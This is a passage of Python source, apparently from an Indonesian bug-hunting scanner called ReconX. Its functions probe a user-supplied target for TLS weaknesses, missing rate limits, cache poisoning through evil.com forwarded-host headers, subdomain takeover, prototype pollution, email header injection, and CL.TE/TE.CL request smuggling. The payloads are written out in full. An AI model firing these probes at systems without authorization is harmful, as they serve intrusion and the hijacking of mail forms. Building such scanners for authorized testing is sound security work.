            # Weak cipher check
            weak = cipher and any(w in cipher[0].upper() for w in ["RC4","DES","NULL","EXPORT","ADH","AECDH","MD5"])
            if weak:
                print(f"  {C.RED}[!] WEAK CIPHER DETECTED!{C.RESET}")
                with results_lock:
                    results.append({"url":f"https://{host}","code":0,"status":f"WEAK-CIPHER: {cipher[0]}","size":0,"final_url":f"https://{host}","label":"tls_scan"})

            # Old TLS version
            if version and version in ("TLSv1", "TLSv1.0", "TLSv1.1"):
                print(f"  {C.RED}[!] OLD TLS VERSION: {version}{C.RESET}")

            if cert:
                subj = dict(x[0] for x in cert.get('subject',[]))
                print(f"  {C.BOLD}  Subject CN    :{C.RESET} {C.YELLOW}{subj.get('commonName','?')}{C.RESET}")
                print(f"  {C.BOLD}  Expires       :{C.RESET} {C.DIM}{cert.get('notAfter','?')}{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] TLS Error: {e}{C.RESET}")

# ── Tool 92: WebSocket Scan ──
def run_websocket(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[WS] WebSocket Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    # Cari WebSocket di source
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    ws_found = []
    if body:
        ws_urls = re.findall(r'["\']wss?://[^"\']+["\']', body, re.I)
        ws_js = re.findall(r'new WebSocket\(["\']([^"\']+)["\']', body, re.I)
        for ws in ws_urls + ws_js:
            ws = ws.strip("'\"")
            print(f"  {C.GREEN}[WS]{C.RESET} {ws}")
            ws_found.append(ws)
            with results_lock:
                results.append({"url":ws,"code":0,"status":"WEBSOCKET-FOUND","size":0,"final_url":ws,"label":"websocket"})

    # Test common WS endpoints
    ws_endpoints = ["/ws","/websocket","/socket","/socket.io","/sockjs","/ws/","/wss/"]
    parsed = urlparse(target)
    for ep in ws_endpoints:
        test_url = target.rstrip("/") + ep
        code, size, final, hdrs, body2 = probe(test_url, timeout=timeout)
        if code and code not in (404, None):
            print(f"  {C.YELLOW}[{code}]{C.RESET} {test_url}  {C.DIM}(HTTP→WS upgrade point?){C.RESET}")
            ws_found.append(test_url)

    if not ws_found:
        print(f"  {C.DIM}Tidak ada WebSocket endpoint ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+]{C.RESET} {len(ws_found)} WebSocket endpoint ditemukan!")

# ── Tool 93: Rate Limit Test ──
def run_rate_limit(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[RATE LIMIT] Rate Limiting Test → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    print(f"  {C.DIM}  Mengirim 20 request cepat...{C.RESET}\n")
    codes = []
    for i in range(20):
        code, size, final, hdrs, body = probe(target, timeout=timeout)
        codes.append(code)
        col, stat = status_color(code)
        sys.stdout.write(f"\r  {col}[{code}]{C.RESET} Request {i+1}/20")
        sys.stdout.flush()
        if code == 429:
            sys.stdout.write("\r\033[K")
            print(f"  {C.GREEN}[✓]{C.RESET} Rate limit aktif pada request ke-{i+1}! (HTTP 429)")
            with results_lock:
                results.append({"url":target,"code":429,"status":"RATE-LIMIT-ACTIVE","size":0,"final_url":target,"label":"rate_limit"})
            break
    sys.stdout.write("\r\033[K")
    code_counts = {c: codes.count(c) for c in set(codes)}
    print(f"  {C.BOLD}  Distribusi response:{C.RESET}")
    for code, count in sorted(code_counts.items()):
        col, stat = status_color(code)
        print(f"    {col}[{code}]{C.RESET} {count}x  {C.DIM}{stat}{C.RESET}")
    if 429 not in codes:
        print(f"\n  {C.YELLOW}[~]{C.RESET} Tidak ada rate limiting terdeteksi — target mungkin vulnerable ke brute force")
        with results_lock:
            results.append({"url":target,"code":0,"status":"NO-RATE-LIMIT","size":0,"final_url":target,"label":"rate_limit"})

# ── Tool 94: HTTP/2 Check ──
def run_http2_check(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[HTTP/2] HTTP/2 Support Check → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    try:
        import ssl as ssl_lib
        parsed = urlparse(target if "://" in target else "https://"+target)
        host = parsed.hostname or target
        port = parsed.port or 443

        ctx = ssl_lib.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl_lib.CERT_NONE
        ctx.set_alpn_protocols(['h2', 'http/1.1'])

        with ctx.wrap_socket(socket.create_connection((host, port), timeout=timeout), server_hostname=host) as s:
            proto = s.selected_alpn_protocol()
            print(f"  {C.BOLD}  ALPN Protocol :{C.RESET} {C.CYAN}{proto or 'Not negotiated'}{C.RESET}")
            if proto == 'h2':
                print(f"  {C.GREEN}[✓] HTTP/2 DIDUKUNG!{C.RESET}")
                with results_lock:
                    results.append({"url":target,"code":0,"status":"HTTP2-SUPPORTED","size":0,"final_url":target,"label":"http2_check"})
            else:
                print(f"  {C.DIM}  HTTP/2 tidak didukung (menggunakan {proto or 'http/1.1'}){C.RESET}")
    except Exception as e:
        # Fallback: check via headers
        code, size, final, hdrs, body = probe(target, timeout=timeout)
        if "h2" in str(hdrs.get("alt-svc","")).lower():
            print(f"  {C.GREEN}[✓] HTTP/2 dideteksi via Alt-Svc header{C.RESET}")
        else:
            print(f"  {C.DIM}Tidak bisa cek HTTP/2: {e}{C.RESET}")

# ── Tool 95: Cache Poisoning Probe ──
def run_cache_poison(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[CACHE] Cache Poisoning Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    poison_headers = [
        {"X-Forwarded-Host": "evil.com"},
        {"X-Host": "evil.com"},
        {"X-Forwarded-Server": "evil.com"},
        {"X-Original-URL": "evil.com"},
        {"X-Rewrite-URL": "evil.com"},
        {"Forwarded": "host=evil.com"},
        {"X-Forwarded-Port": "1337"},
    ]
    for headers in poison_headers:
        try:
            r = SESSION.get(target, timeout=timeout, verify=False,
                            headers=headers, allow_redirects=False)
            body = r.text.lower()
            if "evil.com" in body or "evil.com" in r.headers.get("Location","").lower():
                hdr_str = list(headers.keys())[0]
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}CACHE POISON via {hdr_str}!{C.RESET}")
                found.append(hdr_str)
                with results_lock:
                    results.append({"url":target,"code":r.status_code,"status":f"CACHE-POISON: {hdr_str}","size":0,"final_url":target,"label":"cache_poison"})
            else:
                print(f"  {C.DIM}[-] {list(headers.keys())[0]} → {r.status_code}{C.RESET}")
        except Exception:
            pass
    if not found:
        print(f"\n  {C.DIM}Tidak ada cache poisoning ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} cache poisoning vector!{C.RESET}")

# ── Tool 96: Subdomain Takeover ──
TAKEOVER_CNAMES = {
    "github.io":        "There isn't a GitHub Pages site here",
    "herokudns.com":    "No such app",
    "amazonaws.com":    "NoSuchBucket",
    "cloudfront.net":   "Bad request",
    "fastly.net":       "Fastly error",
    "ghost.io":         "The thing you were looking for is no longer here",
    "helpscoutdocs.com":"No settings were found for this company",
    "desk.com":         "Please try again",
    "cargo.site":       "If you're moving your domain away from Cargo",
    "readme.io":        "Project doesnt exist",
    "zendesk.com":      "Help Center Closed",
    "wpengine.com":     "The site you were looking for",
    "shopify.com":      "Sorry, this shop is currently unavailable",
    "tumblr.com":       "Whatever you were looking for doesn't live here",
    "surge.sh":         "project not found",
    "unbounce.com":     "The requested URL was not found",
    "bitbucket.io":     "Repository not found",
    "netlify.com":      "Not Found",
    "webflow.io":       "The page you are looking for doesn't exist",
}

def run_subdomain_take(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[TAKEOVER] Subdomain Takeover Check → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    if domain.startswith("www."): domain = domain[4:]

    # Get subdomains from cert transparency
    found_subs = set()
    try:
        url = f"https://crt.sh/?q=%.{domain}&output=json"
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200:
            data = json.loads(body)
            for entry in data[:50]:
                for sub in entry.get("name_value","").split("\n"):
                    sub = sub.strip().replace("*.","").lower()
                    if domain in sub: found_subs.add(sub)
    except: pass

    if not found_subs:
        found_subs = {f"dev.{domain}", f"staging.{domain}", f"test.{domain}", f"mail.{domain}"}

    print(f"  {C.DIM}  Cek {len(found_subs)} subdomain...{C.RESET}\n")
    vulnerable = []
    for sub in list(found_subs)[:30]:
        try:
            # Cek CNAME
            import subprocess as sp
            result = sp.run(["nslookup", "-type=CNAME", sub],
                          capture_output=True, text=True, timeout=5)
            cname_out = result.stdout.lower()
            for cname_pattern, fingerprint in TAKEOVER_CNAMES.items():
                if cname_pattern in cname_out:
                    # Cek jika menampilkan error takeover
                    code, size, final, hdrs, body = probe(f"http://{sub}", timeout=timeout)
                    if fingerprint.lower() in body.lower():
                        print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}TAKEOVER POSSIBLE!{C.RESET}")
                        print(f"        Sub    : {sub}")
                        print(f"        CNAME  : {cname_pattern}")
                        print(f"        Reason : {fingerprint[:50]}")
                        vulnerable.append(sub)
                        with results_lock:
                            results.append({"url":sub,"code":code,"status":f"TAKEOVER: {cname_pattern}","size":size,"final_url":sub,"label":"subdomain_take"})
        except Exception:
            pass
        # Also check direct
        code, size, final, hdrs, body = probe(f"http://{sub}", timeout=timeout)
        if code and code not in (404, None):
            print(f"  {C.DIM}[-] {sub} → {code}{C.RESET}")

    if not vulnerable:
        print(f"  {C.DIM}Tidak ada subdomain takeover ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(vulnerable)} subdomain takeover potential!{C.RESET}")

# ── Tool 97: Prototype Pollution ──
def run_prototype(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[PROTO] Prototype Pollution Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    # Server-side prototype pollution payloads
    payloads = [
        "__proto__[testpollution]=injected",
        "constructor.prototype.testpollution=injected",
        "__proto__.testpollution=injected",
        "[__proto__][testpollution]=injected",
    ]
    params = ["?","?options.","?config.","?settings.","?data.","?q.","?filter."]
    found = []
    for param in params:
        for payload in payloads:
            url = target.rstrip("/") + param + payload
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if "injected" in body or "testpollution" in body:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}PROTOTYPE POLLUTION!{C.RESET} → {url[:65]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"PROTO-POLLUTION","size":size,"final_url":final,"label":"prototype"})
                break
    # Also test via POST
    for ep in ["/api/v1/", "/api/", "/"]:
        try:
            url = target.rstrip("/") + ep
            r = SESSION.post(url, json={"__proto__":{"testpollution":"injected"}},
                           timeout=timeout, verify=False)
            if "injected" in r.text or "testpollution" in r.text:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}PROTO POLLUTION via POST!{C.RESET} → {url}")
                found.append(url)
        except: pass
    if not found:
        print(f"  {C.DIM}Tidak ada prototype pollution ditemukan.{C.RESET}")

# ── Tool 98: Email Header Injection ──
def run_email_header(target, timeout=5):
    print(f"\n  {C.PINK}{C.BOLD}[EMAIL HDR] Email Header Injection → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    payloads = [
        "test@test.com%0ACc:injected@evil.com",
        "test@test.com%0ABcc:injected@evil.com",
        "test@test.com\r\nCc:injected@evil.com",
        "test@test.com%0D%0ATo:injected@evil.com",
        'test@test.com" CC:injected@evil.com "',
    ]
    email_endpoints = ["/contact","/feedback","/signup","/register","/subscribe","/api/contact"]
    found = []
    for ep in email_endpoints:
        url = target.rstrip("/") + ep
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code not in (200, 302): continue
        for payload in payloads[:3]:
            try:
                r = SESSION.post(url, data={
                    "email": payload, "name": "test",
                    "message": "test injection", "subject": "test"
                }, timeout=timeout, verify=False)
                # Cari error atau anomali
                if r.status_code == 200 and any(kw in r.text.lower() for kw in ["sent","success","thank"]):
                    print(f"  {C.YELLOW}[~]{C.RESET} Form submit sukses dengan payload → {ep}")
                    print(f"       {C.DIM}Perlu verifikasi manual apakah header injected{C.RESET}")
                    found.append(ep)
                    with results_lock:
                        results.append({"url":url,"code":r.status_code,"status":"EMAIL-HDR-CANDIDATE","size":0,"final_url":url,"label":"email_header"})
                    break
            except: pass
    if not found:
        print(f"  {C.DIM}Tidak ada endpoint email form ditemukan.{C.RESET}")

# ── Tool 99: Advanced HTTP Smuggling ──
def run_smuggle_adv(target, timeout=8):
    print(f"\n  {C.RED}{C.BOLD}[SMUGGLE ADV] Advanced HTTP Smuggling → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    results_smuggle = []

    # CL.TE probe
    cl_te = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
        f"G"
    )
    # TE.CL probe
    te_cl = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"5c\r\n"
        f"GPOST / HTTP/1.1\r\n"
        f"Content-Type: x-www-form-urlencoded\r\n"
        f"Content-Length: 15\r\n"
        f"\r\n"
        f"x=1\r\n"
        f"0\r\n"
        f"\r\n"
    )
    for name, payload in [("CL.TE", cl_te), ("TE.CL", te_cl)]:
        try:
            s = socket.create_connection((host, port), timeout=timeout)
            s.sendall(payload.encode())
            resp = b""
            s.settimeout(3)
            try:
                while True:
                    chunk = s.recv(1024)
                    if not chunk: break
                    resp += chunk
            except: pass
            s.close()
            resp_str = resp.decode(errors="ignore")
            if "400" in resp_str[:50] or "505" in resp_str[:50]:
                print(f"  {C.YELLOW}[~]{C.RESET} {name}: Anomali response → {resp_str[:80].strip()}")
                results_smuggle.append(name)
            elif "200" in resp_str[:50]:
                print(f"  {C.GREEN}[{name}]{C.RESET} Response: {resp_str[:80].strip()}")
            else:
                print(f"  {C.DIM}[-] {name}: {resp_str[:60].strip()}{C.RESET}")
        except Exception as e:
            print(f"  {C.DIM}[-] {name}: {str(e)[:50]}{C.RESET}")

    print(f"\n  {C.DIM}  Konfirmasi manual dengan Burp Suite HTTP Request Smuggler{C.RESET}")
    if results_smuggle:
        with results_lock:
            results.append({"url":target,"code":0,"status":f"SMUGGLE-ANOMALY: {', '.join(results_smuggle)}","size":0,"final_url":target,"label":"smuggle_adv"})


def network_menu():
    while True:
        clear()
        print(MAIN_BANNER)
        print(f"  {C.TEAL}{C.BOLD}{'═'*55}{C.RESET}")
        print(f"  {C.TEAL}{C.BOLD}  🌐  NETWORK TOOLS{C.RESET}")
        print(f"  {C.TEAL}{'═'*55}{C.RESET}\n")

        sections = [
            ("── 🔬 Diagnostik ──",    ["1","2","3","12","13"]),
            ("── 📡 Info & Recon ──",  ["4","5","6","7","8","16","17"]),
            ("── 📊 Monitoring ──",    ["9","10","11","14"]),
            ("── 🧮 Tools ──",         ["15"]),
        ]
        for sec_title, keys in sections:
            print(f"  {C.CYAN}{C.BOLD}  {sec_title}{C.RESET}\n")
            for k in keys:
                if k in NETWORK_MODES:
                    _, title, desc = NETWORK_MODES[k]
                    print(f"  {C.GREEN}[ {k:>2} ]{C.RESET}  {C.BOLD}{title}{C.RESET}")
                    print(f"  {C.DIM}         {desc}{C.RESET}\n")

        print(f"  {C.DIM}[  0 ]  ← Kembali{C.RESET}")
        print(f"\n  {C.TEAL}{'═'*55}{C.RESET}")
        pilihan = input(f"\n  {C.CYAN}➤ Pilih [1-17] atau 0: {C.RESET}").strip()

        if pilihan == "0":
            return

        elif pilihan not in NETWORK_MODES:
            print(f"  {C.RED}[!] Pilihan tidak valid!{C.RESET}")
            time.sleep(1)
            continue

        mode_key = NETWORK_MODES[pilihan][0]
        title    = NETWORK_MODES[pilihan][1]

        # Tools yang tidak butuh input
        if mode_key in ("speedtest","myip","wifi","iface","bandwidth","arp","conntest"):
            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  {title}{C.RESET}")
            print(f"  {C.CYAN}{'─'*55}{C.RESET}")
            if mode_key == "speedtest":    net_speedtest()
            elif mode_key == "myip":       net_myip()
            elif mode_key == "wifi":       net_wifi_info()
            elif mode_key == "iface":      net_interface_info()
            elif mode_key == "bandwidth":
                dur = input(f"\n  {C.YELLOW}➤ Durasi monitor (detik) [Enter=10]: {C.RESET}").strip()
                net_bandwidth_monitor(int(dur) if dur.isdigit() else 10)
            elif mode_key == "arp":        net_arp_scan()
            elif mode_key == "conntest":   net_conn_test()
            input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
            continue

        # Tools yang butuh input host/url/target
        print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
        print(f"  {C.BOLD}  {title}{C.RESET}")
        print(f"  {C.CYAN}{'─'*55}{C.RESET}")

        if mode_key in ("ping","traceroute","portscan","dns_res","packetloss","lanscan"):
            hint = "Contoh: google.com atau 8.8.8.8"
            target = input(f"\n  {C.YELLOW}➤ Host/IP [{hint}]: {C.RESET}").strip()
            if not target:
                print(f"  {C.RED}[!] Target kosong!{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}"); continue

            if mode_key == "ping":
                n = input(f"  {C.CYAN}➤ Jumlah ping [Enter=5]: {C.RESET}").strip()
                net_ping(target, int(n) if n.isdigit() else 5)
            elif mode_key == "traceroute":
                net_traceroute(target)
            elif mode_key == "portscan":
                print(f"  {C.DIM}  Range: 'common' atau '1-1024' atau '80-8080'{C.RESET}")
                rng = input(f"  {C.CYAN}➤ Port range [Enter=common]: {C.RESET}").strip() or "common"
                net_portscan(target, rng)
            elif mode_key == "dns_res":
                net_dns_resolve(target)
            elif mode_key == "packetloss":
                n = input(f"  {C.CYAN}➤ Jumlah test [Enter=20]: {C.RESET}").strip()
                net_packet_loss(target, int(n) if n.isdigit() else 20)
            elif mode_key == "lanscan":
                sub = input(f"  {C.CYAN}➤ Subnet (misal 192.168.1) [Enter=auto]: {C.RESET}").strip() or None
                net_lan_scan(sub)

        elif mode_key == "timing":
            url = input(f"\n  {C.YELLOW}➤ URL target (http/https): {C.RESET}").strip()
            if not url: print(f"  {C.RED}[!] URL kosong!{C.RESET}")
            else:
                if not url.startswith("http"): url = "http://" + url
                n = input(f"  {C.CYAN}➤ Jumlah request [Enter=5]: {C.RESET}").strip()
                net_http_timing(url, int(n) if n.isdigit() else 5)

        elif mode_key == "headers":
            url = input(f"\n  {C.YELLOW}➤ URL target: {C.RESET}").strip()
            if not url: print(f"  {C.RED}[!] URL kosong!{C.RESET}")
            else:
                if not url.startswith("http"): url = "http://" + url
                net_header_inspect(url)

        elif mode_key == "subnet":
            cidr = input(f"\n  {C.YELLOW}➤ IP/CIDR (misal 192.168.1.0/24): {C.RESET}").strip()
            if not cidr: print(f"  {C.RED}[!] Input kosong!{C.RESET}")
            else: net_subnet_calc(cidr)

        elif mode_key == "macvendor":
            mac = input(f"\n  {C.YELLOW}➤ MAC Address (misal AA:BB:CC:DD:EE:FF): {C.RESET}").strip()
            if not mac: print(f"  {C.RED}[!] MAC kosong!{C.RESET}")
            else: net_mac_vendor(mac)

        input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")


def main():
    while True:
        main_menu()
        pilihan = input(f"\n  {C.CYAN}➤ Pilih kategori [1-4] atau 0 untuk keluar: {C.RESET}").strip()

        if pilihan == "0":
            clear()
            print(f"\n  {C.CYAN}{C.BOLD}  ReconX v3.0 — Sampai jumpa! 👋{C.RESET}\n")
            sys.exit(0)
        elif pilihan == "1":
            bug_hunter_menu()
        elif pilihan == "2":
            style_menu()
        elif pilihan == "3":
            download_menu()
        elif pilihan == "4":
            network_menu()
        else:
            print(f"\n  {C.RED}[!] Pilihan tidak valid!{C.RESET}")
            time.sleep(1)
    pass


# ─────────────────────────────────────────────────────────────────
#  FUNGSI ENTRY POINT — dipanggil oleh login.py
# ─────────────────────────────────────────────────────────────────
def menu_utama(status):
    """
    Entry point dari login.py.
    Hanya bisa diakses jika status == True (sudah login).
    """
    # Tolak akses jika status False
    if not status:
        print(f"\n  {C.RED}{C.BOLD}⛔ Akses Ditolak! Status login tidak valid.{C.RESET}\n")
        sys.exit()

    # Jika status True, jalankan menu ReconX
    main()
